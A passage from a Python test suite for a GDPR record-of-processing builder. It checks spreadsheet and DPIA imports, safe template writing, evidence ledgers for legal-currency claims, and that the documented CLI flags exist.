                     "United States: dpf\n")
    outp = d / "sub-out.yaml"
    proc = run(IMPORT_XLSX, sheet, "--into", EXAMPLE, "--out", outp)
    a0 = yaml.safe_load(outp.read_text())["activities"][0] if outp.exists() else {}
    check("xlsx-merge-keeps-unstated-subfields",
          proc.returncode == 0
          and a0.get("retention", {}).get("criteria", "").startswith("Employment-claim")
          and a0.get("transfers", [{}])[0].get("docs", "").startswith("Vendor DPF"),
          proc.stderr)

    # 19. A workbook rendered by build_ropa is refused with a clear message.
    proc = run(BUILD, EXAMPLE, "--outdir", d / "rend", "--format", "xlsx")
    rendered = next((d / "rend").glob("*.xlsx"), None)
    proc2 = run(IMPORT_XLSX, rendered, "--out", d / "rend.yaml") if rendered else proc
    check("xlsx-rendered-record-refused-clearly",
          proc2.returncode == 1 and "rendered by build_ropa.py" in proc2.stderr,
          proc.stderr, proc2.stderr)

    # 20. Two headers mapping to one field are refused; the bare "Activity"
    #     header no longer maps to id.
    sheet = d / "dup.csv"
    sheet.write_text("ID,Role,Purpose,Purposes of processing\nx,controller,a,b\n")
    proc = run(IMPORT_XLSX, sheet, "--out", d / "dup.yaml")
    check("xlsx-duplicate-header-mapping-refused",
          proc.returncode == 1 and "both map to purposes" in proc.stderr, proc.stderr)

    # 21. --template refuses a non-template suffix, an existing path and a
    #     symlink; never writes through the link.
    victim = d / "victim.txt"
    victim.write_text("victim\n")
    link = d / "tmpl.csv"
    try:
        link.symlink_to(victim)
    except OSError:
        pass
    p1 = run(IMPORT_XLSX, "--template", d / "reg.yaml")
    p2 = run(IMPORT_XLSX, "--template", link)
    p3 = run(IMPORT_XLSX, "--template", d / "new.csv")
    check("xlsx-template-never-overwrites",
          p1.returncode == 1 and p2.returncode == 1
          and victim.read_text() == "victim\n"
          and p3.returncode == 0 and (d / "new.csv").read_text().startswith("id,"),
          p1.stderr, p2.stderr, p3.stderr)

    # 22. A review date with trailing text is refused, never truncated.
    sheet = d / "date.csv"
    sheet.write_text("id,role,last_reviewed\nx,controller,"
                     "2026-01-15 (draft - not actually reviewed)\n")
    proc = run(IMPORT_XLSX, sheet, "--out", d / "date.yaml")
    check("xlsx-review-date-not-truncated",
          proc.returncode == 1 and "last_reviewed must be a real ISO date" in proc.stderr,
          proc.stderr)

    # 23. import_xlsx --into a register with a list id: clean failure.
    reg = base()
    reg["activities"][1]["id"] = ["a", "b"]
    sheet = d / "listid.csv"
    sheet.write_text("id,role\nnew-one,controller\n")
    proc = run(IMPORT_XLSX, sheet, "--into", write("listid", reg), "--out",
               d / "listid-out.yaml")
    check("xlsx-into-malformed-id-fails-clean",
          proc.returncode == 1 and clean(proc), proc.stderr)

    # 24. import_dpia: only an EU/UK declaration is an Art. 36 answer; EU and
    #     UK declarations that disagree (no risk register) stop the import.
    def dpia(name, manifest, *extra):
        mp = d / f"{name}.json"
        mp.write_text(_json.dumps(manifest))
        return run(IMPORT, mp, *extra)
    p1 = dpia("ke", _manifest(jurisdictions=["eu-gdpr", "ke-dpa"], art36=None,
                              blocks=[], regulatorConclusions={
                                  "ke-dpa": {"priorConsultation": True}}),
              EXAMPLE, "--activity", "ke-x", "--role", "controller",
              "--out", d / "ke.yaml", "--json")
    ref1 = (_json.loads(p1.stdout).get("derived_dpia_ref") or {}) if p1.returncode == 0 else {}
    p2 = dpia("euuk", _manifest(art36=None, blocks=[], regulatorConclusions={
        "eu-gdpr": {"priorConsultation": False},
        "uk-gdpr": {"priorConsultation": True}}),
        EXAMPLE, "--activity", "eu-uk", "--role", "controller",
        "--out", d / "euuk.yaml")
    check("dpia-art36-only-from-gdpr-declarations",
          p1.returncode == 0 and "art36" not in ref1
          and p2.returncode == 3, p1.stdout, p1.stderr, p2.stderr)

    # 25. Re-importing a different DPIA never mixes two assessments.
    first = d / "dpia1.yaml"
    dpia("d1", _manifest(), EXAMPLE, "--activity", "bio", "--role", "controller",
         "--out", first)
    second = _manifest(date="2026-09-01", art36=None, blocks=[],
                       regulatorConclusions={"eu-gdpr": {"priorConsultation": False}})
    pm = dpia("d2m", second, first, "--activity", "bio", "--prefer", "manifest",
              "--out", d / "dpia2m.yaml")
    pr = dpia("d2r", second, first, "--activity", "bio", "--prefer", "register",
              "--out", d / "dpia2r.yaml")
    def ref_in(path):
        if not path.exists():
            return {}
        return next(a for a in yaml.safe_load(path.read_text())["activities"]
                    if a["id"] == "bio").get("dpia_ref", {})
    rm, rr = ref_in(d / "dpia2m.yaml"), ref_in(d / "dpia2r.yaml")
    check("dpia-reimport-never-mixes-two-assessments",
          pm.returncode == 0 and rm.get("date") == "2026-09-01"
          and "residual_summary" not in rm and rm.get("art36") is False
          and pr.returncode == 0 and rr.get("date") == "2026-07-25"
          and rr.get("art36") is True and "1 High" in rr.get("residual_summary", ""),
          pm.stderr, pr.stderr, f"{rm}\n{rr}\n")

    # 26. --check --json prints only JSON on stdout.
    proc = dpia("chk", _manifest(), EXAMPLE, "--activity", "hr-recruitment",
                "--check", "--json")
    try:
        _json.loads(proc.stdout)
        parsed = True
    except ValueError:
        parsed = False
    check("dpia-check-json-is-pure-json",
          proc.returncode == 0 and parsed, proc.stdout, proc.stderr)
    return ok


def run_currency_evidence(tmp):
    """v0.14.1: scripts/check_currency_evidence.py re-checks a pass's ledger
    against the fetch results committed beside it. Each case builds a small
    ledger and evidence folder and expects the named verdict."""
    ok = True

    def check(name, passed, *streams):
        nonlocal ok
        print(f"{'PASS' if passed else 'FAIL'}  {name}")
        if not passed:
            for s in streams:
                sys.stderr.write(str(s))
            ok = False

    script = str(ROOT / "scripts" / "check_currency_evidence.py")
    official = "https://www.legislation.gov.uk/example/section/1"
    secondary = "https://lawfirm.example.com/alert"
    page = ("URL: " + official + "\nFetched (HTTP 200 OK).\n<fetched-web-content>\n"
            "The duty does not apply to an enterprise employing fewer than 250 persons.\n"
            "[The verbatim page text stops here; a summary follows]\n"
            "The summary says the threshold is 999 persons.\n</fetched-web-content>\n")
    alert = "URL: " + secondary + "\nThe firm reports the same threshold of 250 persons.\n"

    def row(outcome, urls, quote):
        return json.dumps({"file": "references/guidance.md", "line": 1, "claim": "c",
                           "outcome": outcome, "urls": urls, "quote": quote,
                           "edit": False, "note": ""})

    def build(name, rows, saves, exempt=""):
        """saves: {file name: text}. Imports them the way a pass does."""
        root = tmp / ("evidence-" + name)
        ldir = root / "references" / "currency-ledger"
        ldir.mkdir(parents=True)
        (ldir / "2020-01-01.jsonl").write_text("\n".join(rows) + "\n", encoding="utf-8")
        if exempt:
            (ldir / "NO-EVIDENCE").write_text(exempt + "\n", encoding="utf-8")
        if saves is not None:
            fetched = root / "fetched"
            fetched.mkdir()
            for fn, text in saves.items():
                (fetched / fn).write_text(text, encoding="utf-8")
            r = subprocess.run([sys.executable, script, "--import", str(fetched),
                                "2020-01-01", str(root)], capture_output=True, text=True)
            assert r.returncode == 0, r.stdout + r.stderr
        return root

    def verdict(root):
        r = subprocess.run([sys.executable, script, str(root)], capture_output=True, text=True)
        return r.returncode, r.stdout + r.stderr

    good = [row("VERIFIED", [official], "employing fewer than 250 persons"),
            row("NOT CHECKED", [], "")]
    root = build("clean", good, {"001.txt": page})
    code, out = verdict(root)
    check("evidence-clean-ledger-passes", code == 0 and "1 re-checked" in out, out)

    folder = root / "references" / "currency-ledger" / "2020-01-01.fetched"
    with open(folder / "001.txt", "a", encoding="utf-8") as f:
        f.write("edited\n")
    code, out = verdict(root)
    check("evidence-edited-save-fails", code == 1 and "was changed after" in out, out)

    root = build("misquote", [row("VERIFIED", [official], "employing fewer than 500 persons")],
                 {"001.txt": page})
    code, out = verdict(root)
    check("evidence-quote-not-in-save-fails", code == 1 and "not found in its saves" in out, out)

    root = build("summary", [row("VERIFIED", [official], "threshold is 999 persons")],
                 {"001.txt": page})
    code, out = verdict(root)
    check("evidence-quote-from-tool-summary-fails", code == 1 and "not found in its saves" in out, out)

    root = build("nosave", [row("VERIFIED", [official, "https://www.legislation.gov.uk/other"],
                                "employing fewer than 250 persons")], {"001.txt": page})
    code, out = verdict(root)
    check("evidence-url-without-save-fails", code == 1 and "no saved fetch" in out, out)

    root = build("secondary-verified", [row("VERIFIED", [secondary], "threshold of 250 persons")],
                 {"001.txt": alert})
    code, out = verdict(root)
    check("evidence-verified-needs-official-host", code == 1 and "cites no official host" in out, out)

    root = build("withheld", [row("CORROBORATED", [secondary], "threshold of 250 persons")],
                 {"001.txt": alert})
    code, out = verdict(root)
    kept = (root / "references" / "currency-ledger" / "2020-01-01.fetched" / "001.txt").exists()
    check("evidence-secondary-save-kept-by-checksum-only",
          code == 0 and not kept and "1 not re-checkable" in out, out)

    root = build("missing", good, None)
    code, out = verdict(root)
    check("evidence-ledger-without-folder-fails", code == 1 and "no evidence folder" in out, out)

    root = build("exempt", good, None, exempt="2020-01-01.jsonl")
    code, out = verdict(root)
    check("evidence-listed-legacy-ledger-passes", code == 0 and "no evidence committed" in out, out)

    r = subprocess.run([sys.executable, script, str(ROOT)], capture_output=True, text=True)
    check("evidence-repo-ledgers-pass", r.returncode == 0, r.stdout, r.stderr)
    return ok


def run_docs_contract(tmp):
    """The docs are part of the skill: SKILL.md drives the agent, so a flag or
    seed id it names that the scripts do not know breaks a documented flow
    (v0.13.0: SKILL.md named a seed by its activity id). Also covers CLI paths
    no other check exercised."""
    import re as _re
    ok = True
    SEED = ROOT / "scripts" / "seed.py"

    def check(name, passed, *streams):
        nonlocal ok
        print(f"{'PASS' if passed else 'FAIL'}  {name}")
        if not passed:
            for st in streams:
                sys.stderr.write(st if isinstance(st, str) else repr(st) + "\n")
        ok = ok and passed

    def run(*cmd):
        return subprocess.run([sys.executable, *map(str, cmd)],
                              capture_output=True, text=True)

    skill = (ROOT / "SKILL.md").read_text()
    readme = (ROOT / "README.md").read_text()

    # 1. Frontmatter: name + description, description within the 1024 cap.
    fm = yaml.safe_load(skill.split("---")[1])
    desc = fm.get("description", "") if isinstance(fm, dict) else ""
    check("skill-frontmatter-within-limits",
          isinstance(fm, dict) and fm.get("name") == "ropa-builder"
          and 0 < len(desc) <= 1024, f"description is {len(desc)} chars\n")

    # 2. SKILL.md's canonical version is the newest CHANGELOG entry.
    v_skill = _re.search(r"Canonical version: \*\*(v[\d.]+)\*\*", skill)
    v_log = _re.search(r"^### (v[\d.]+)", (ROOT / "CHANGELOG.md").read_text(), _re.M)
    check("skill-version-matches-changelog",
          bool(v_skill and v_log) and v_skill.group(1) == v_log.group(1),
          f"{v_skill and v_skill.group(1)} vs {v_log and v_log.group(1)}\n")

    # 3. Every --flag a doc attributes to a script exists in its --help.
    helps = {}
    unknown = []
    for doc_name, text in (("SKILL.md", skill), ("README.md", readme)):
        uses = []  # (script, flags)
        for block in _re.findall(r"```[^\n]*\n(.*?)```", text, _re.S):
            script = None
            for line in block.splitlines():
                bare = line.strip()
                if not bare or bare.startswith("#"):
                    script = None  # a comment or blank line ends the command
                    continue
                m = _re.search(r"scripts/(\w+)\.py", line)
                if m:
                    script = m.group(1)
                elif not bare.startswith(("[", "--")):
                    script = None  # another command (pip, …)
                if script:
                    uses.append((script, _re.findall(r"(?<![\w-])(--[a-z][a-z-]*)", line)))
        for m in _re.finditer(r"`python3 scripts/(\w+)\.py([^`]*)`", text):
            uses.append((m.group(1), _re.findall(r"(?<![\w-])(--[a-z][a-z-]*)", m.group(2))))
        for script, flags in uses:
            if script not in helps:
                path = ROOT / "scripts" / f"{script}.py"
                helps[script] = run(path, "--help").stdout if path.is_file() else None
            for f in flags:
                if helps[script] is None or f not in helps[script]:
                    unknown.append(f"{doc_name}: {script}.py {f}")
    check("documented-flags-exist", not unknown, "\n".join(sorted(set(unknown))) + "\n")

    # 4. Every seed id in SKILL.md's estimate table is a real seed id.
    listing = run(SEED, "--list").stdout
    seed_ids = {ln.split()[1] for ln in listing.splitlines() if ln.startswith("seed ")}
    table = skill.split("| Public evidence | Instantiate |", 1)[1].split("\n\n", 1)[0]
    named = set(_re.findall(r"`([a-z0-9-]+)`", table)) - {"vendors"}
    check("documented-seed-ids-exist",
          bool(named) and named <= seed_ids, f"unknown: {sorted(named - seed_ids)}\n")

    # 5. Paths no other check exercised: build --role / --include-retired,
    #    import_dpia --status, import_xlsx --sheet.
    reg = base()
    reg["activities"][0]["status"] = "retired"
    path = tmp / "docs-retired.yaml"
    path.write_text(yaml.safe_dump(reg, sort_keys=False))
    p1 = run(BUILD, path, "--outdir", tmp / "docs-r1")
    p2 = run(BUILD, path, "--outdir", tmp / "docs-r2", "--include-retired")
    p3 = run(BUILD, EXAMPLE, "--outdir", tmp / "docs-r3", "--role", "processor")
    n1 = len(list((tmp / "docs-r1").glob("*.docx")))
    n2 = len(list((tmp / "docs-r2").glob("*.docx")))
    n3 = [f.name for f in (tmp / "docs-r3").glob("*.docx")]
    check("build-role-and-include-retired-select-records",
          p1.returncode == 0 and n1 == 1 and p2.returncode == 0 and n2 == 2
          and p3.returncode == 0 and len(n3) == 1 and "_Processor_" in n3[0],
          p1.stderr, p2.stderr, p3.stderr, f"{n1} {n2} {n3}\n")

    import json as _json
    mp = tmp / "docs-manifest.json"
    mp.write_text(_json.dumps(_manifest()))
    out = tmp / "docs-status.yaml"
    pr = run(IMPORT, mp, EXAMPLE, "--activity", "bio-active", "--role", "controller",
             "--status", "active", "--out", out)
    st = next((a.get("status") for a in yaml.safe_load(out.read_text())["activities"]
               if a["id"] == "bio-active"), None) if out.exists() else None
    from openpyxl import Workbook
    wb = Workbook()
    wb.active.title = "Notes"
    wb.active.append(["id", "role"])
    wb.active.append(["not-this", "controller"])
    ws = wb.create_sheet("RoPA")
    ws.append(["id", "role", "purposes"])
    ws.append(["from-named-sheet", "controller", "Payroll"])
    book = tmp / "docs-sheets.xlsx"
    wb.save(book)
    xo = tmp / "docs-sheet.yaml"
    px = run(IMPORT_XLSX, book, "--sheet", "RoPA", "--out", xo)
    ids = [a["id"] for a in yaml.safe_load(xo.read_text())["activities"]] if xo.exists() else []
    check("import-status-and-sheet-flags-honoured",
          pr.returncode == 0 and st == "active"
          and px.returncode == 0 and ids == ["from-named-sheet"],
          pr.stderr, px.stderr, f"{st} {ids}\n")
    return ok


class _Tally:
    """Counts the PASS / FAIL / SKIP lines every check prints, so the summary
    is what actually ran — not a hand-kept sum that silently drifts, nor a
    skipped check reported as passed."""

    def __init__(self, stream):
        self.stream = stream
        self.counts = {"PASS": 0, "FAIL": 0, "SKIP": 0}
        self.skipped = []
        self._at_line_start = True

    def write(self, text):
        for line in text.splitlines(keepends=True):
            if self._at_line_start:
                for tag in self.counts:
                    if line.startswith(tag + " "):
                        self.counts[tag] += 1
                        if tag == "SKIP":
                            self.skipped.append(line.split()[1])
            self._at_line_start = line.endswith("\n")
        return self.stream.write(text)

    def flush(self):
        self.stream.flush()


def main():
    import os
    if len(sys.argv) > 1:
        print(__doc__.strip())
        print("\nEnvironment: DPIA_GENERATOR_DIR=<dpia-generator checkout with "
              "node_modules> enables the live parity check; REQUIRE_LIVE_PARITY=1 "
              "turns its SKIP into a failure (CI sets both).")
        sys.exit(0 if sys.argv[1] in ("-h", "--help") else 2)
    tally = _Tally(sys.stdout)
    sys.stdout = tally
    failures = 0
    with tempfile.TemporaryDirectory() as tmpdir:
        tmp = Path(tmpdir)
        for name, mutation, extra, expected in CASES:
            if not run_case(name, mutation, extra, expected, tmp):
                failures += 1
        if not run_build(tmp):
            failures += 1
        if not run_import(tmp):
            failures += 1
        if not run_v10(tmp):
            failures += 1
        if not run_export(tmp):
            failures += 1
        if not run_vendor_library(tmp):
            failures += 1
        if not run_overlay(tmp):
            failures += 1
        if not run_seed_checks(tmp):
            failures += 1
        if not run_dpia_contract(tmp):
            failures += 1
        if not run_hardening(tmp):
            failures += 1
        if not run_v12_3(tmp):
            failures += 1
        if not run_v12_4(tmp):
            failures += 1
        if not run_v13(tmp):
            failures += 1
        if not run_docs_contract(tmp):
            failures += 1
        if not run_currency_evidence(tmp):
            failures += 1
    sys.stdout = tally.stream
    c = tally.counts
    require_live = os.environ.get("REQUIRE_LIVE_PARITY") == "1"
    if require_live and tally.skipped:
        print(f"\nREQUIRE_LIVE_PARITY=1 but skipped: {', '.join(tally.skipped)}")
        failures += 1
    # A False return from a section counts once in `failures`, but each failed
    # check is already reported by name above.
    summary = f"{c['PASS']} passed, {c['FAIL']} failed, {c['SKIP']} skipped"
    if failures or c["FAIL"]:
        print(f"\nFAILURES present — see FAIL lines above ({summary})")
    else:
        print(f"\n{summary} — all {c['PASS'] + c['SKIP']} named checks ran clean")
    sys.exit(1 if (failures or c['FAIL']) else 0)


if __name__ == "__main__":
    main()
